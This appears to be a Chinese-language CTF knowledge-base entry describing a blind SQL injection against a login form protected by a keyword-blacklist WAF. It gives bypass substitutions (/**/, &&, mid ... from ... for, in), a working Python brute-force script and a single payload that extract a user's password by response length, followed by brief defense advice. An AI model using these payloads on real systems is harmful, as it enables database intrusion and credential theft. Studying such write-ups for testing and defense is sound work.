---
id: web-generic-sqli-login-waf-blacklist-comment-ampersand-mid-from-for-in-length-blind
title: 登录框 WAF 黑名单（sleep|benchmark|=|like|regexp|and|substr|union|空白|逗号|ascii|>）绕过：/**/ 代空格、&& 代 and、mid(... from N for 1) in ('c') 免逗号免等号，按响应长度 75 布尔盲注出目标用户密码
type: scenario
domain: web
path: web/generic/sqli
technique: login-waf-blacklist-mid-from-for-in-length-blind
tags:
- sqli
- mysql
- waf-bypass
- blind
- length-oracle
- mid
- from-for
- login
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1439
  verified_at: '2026-12-20T20:11:10+08:00'
  notes: 已对照原文与截图核对：WAF 黑名单、/**/、&&、mid from for、in、响应长度 75 oracle 与脚本一致
url: /docs/web/generic/sqli/web-generic-sqli-login-waf-blacklist-comment-ampersand-mid-from-for-in-length-blind/
draft: false
kb_aliases:
- sql.php waf 绕过
- /**/ && mid from for in 盲注
- mid(passwd from 1 for 1) in ('f')
- 响应长度 布尔盲注
- 登录框 WAF 关键字绕过
- wuyanzu passwd 盲注
---

## 一句话结论

登录页 `uname` 被直接拼进 SQL，WAF 用正则黑名单过滤 `sleep|benchmark|=|like|regexp|and|\|%|substr|union|\s+|group|floor|user|extractvalue|UpdateXml|ord|lpad|rpad|left|>|,|ascii` 等。可用 `/**/` 代替空格、`&&` 代替 `and`、MySQL 的 `mid(str from N for 1)` 代替 `substr`/`ascii`（`from..for` 免逗号）、`in ('c')` 代替 `=`，再用 `limit 1#` 收尾；条件真假时响应长度不同（真 = 75 字节），逐字符盲注出目标用户名的 `passwd` 列（即 flag）。

## 原理

- **入口**：登录表单 POST `uname`、`passwd`、`submit=login`；响应里有提示注释 `<!--create table users ...id username passwd -->`。
- **目标**：先用弱口令 `admin/admin123` 登录，页面提示只有 `wuyanzu` 才能拿 flag → 目标是 `users` 表中 `wuyanzu` 的 `passwd` 列。
- **WAF**：用 Burp Intruder Fuzz 后，响应直接回显黑名单：
  `waf:/sleep|benchmark|=|like|regexp|and|\|%|substr|union|\s+|group|floor|user|extractvalue|UpdateXml|ord|lpad|rpad|left|>|,|ascii/i !!! (trust me,no one can bypass it)`
- **逐项绕过**：
  - 空白被 `\s+` 拦 → 用 `/**/`（`mid` 与 `(` 之间、`from` 前后）；
  - `and` 被拦 → 用 `&&` 代替（URL 编码 `%26%26`）；
  - `substr`、`ascii`（以及 `ord`、`left`、`lpad`、`rpad`）被拦 → 用 `mid()`（`substr` 的同义词）；
  - `,` 被拦 → `mid(passwd from 1 for 1)` 的 `from/for` 写法；
  - `=` 被拦 → 用 `in ('f')`；
  - `>`、`<` 被拦且 `sleep`/`benchmark` 被拦 → 不做大小/时间比较，直接按字符集枚举，改用**响应长度**作布尔 oracle（原文：SQL 语句执行和不执行返回的长度不一样；脚本判定条件为响应长度 75）；
  - `union` 被拦 → 不用联合查询；`#` 注释尾部，`limit 1` 限定一行。
- **载荷**：`wuyanzu'/**/%26%26/**/mid(passwd/**/from/**/1/**/for/**/1)/**/in/**/('f')/**/limit/**/1%23`，拼进 SQL 后是 `... uname='wuyanzu'/**/&&/**/mid(passwd from 1 for 1) in ('f') limit 1#`。
- **脚本**：字符集 `}{-0123456789abcdefghijklmnopqrstuvwxyz`，外层 i 从 1 到 49，内层逐字符尝试；`len(r.text) == 75` 即命中，命中 `}` 结束（说明口令以 `}` 结尾，即 flag）。

## 触发条件

- 登录用户名参数可闭合单引号并直接拼接进 SQL；
- 存在关键字黑名单 WAF，但没有拦 `/**/`、`&&`、`mid`、`in`、`from`、`for`、`#`、`limit`、`passwd`；
- 条件真假对应可区分的响应（本例为响应长度差；也可用其它 oracle）；
- 已知目标用户名（wuyanzu）与敏感列名（passwd）。

## 利用步骤

1. 弱口令 admin/admin123 登录，得到「only wuyanzu can get the flag」提示；Fuzz 请求得到 WAF 黑名单与 `users(id, username, passwd)` 表结构提示。
2. 试发送 `uname=wuyanzu'/**/&&/**/mid(passwd/**/from/**/1/**/for/**/1)/**/in/**/('a')/**/limit/**/1%23`，确认真/假条件下响应长度不同（真 = 75）。
3. 用脚本：i = 1..49、内层遍历字符集，按 `len(r.text) == 75` 判断命中，把字符拼起来；遇到 `}` 打印 flag 退出。
4. 得到 `wuyanzu` 的 `passwd` 即 flag。

## PoC

```python
import requests

flag = ''
chars = "}{-0123456789abcdefghijklmnopqrstuvwxyz"
url = "http://<host>/sql.php"
for i in range(1, 50):
    for char in chars:
        datas = {
            "uname": "wuyanzu'/**/&&/**/mid(passwd/**/from/**/" + str(i) + "/**/for/**/1)/**/in/**/('" + char + "')/**/limit/**/1#",
            "passwd": "rte",
            "submit": "login",
        }
        r = requests.post(url=url, data=datas)
        if len(r.text) == 75:
            flag += char
            print("[-] " + flag, end="\r", flush=True)
            if char == '}':
                print("[+] " + flag)
                exit()
```

```text
# 手工验证用的单条 payload（&& 与 # 需 URL 编码）
wuyanzu'/**/%26%26/**/mid(passwd/**/from/**/1/**/for/**/1)/**/in/**/('f')/**/limit/**/1%23
```

## 变体与关联

- 同类「关键字黑名单 + 换同义写法」：`/**/` 代空格与 `mid(... from ... for ...)` 免逗号的其它案例见 [[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]、[[web-generic-sqli-xor-not-boolean-blind-paren-space-no-comment]]、[[web-generic-sqli-login-double-write-space-comment-ascii-boolean-blind]]、[[web-generic-sqli-in-numeric-exp710-from-for-ascii-bypass]]。
- 若不能用长度 oracle：可换 `if(...)` 报错/时间盲注（本题 `sleep`/`benchmark` 被拦，故原文走长度差）。
- `in ('c')` 也可换成 `like 'c'`（本题 like 被拦）或 `regexp`（被拦）。

## 检测与防御

- 根治：登录查询全部参数化（prepared statement），不拼接 `uname`。
- WAF 黑名单只是障眼法；要覆盖 `/**/` 注释、`&&`、`mid`、`in`、`from/for` 等合法 SQL 语法组合，并配合响应长度/时间统一化。
- 登录失败信息与响应长度要统一，避免成为布尔 oracle。
- 日志：关注 `/**/`、`&&`、`from ... for`、`in (` 等可疑组合。
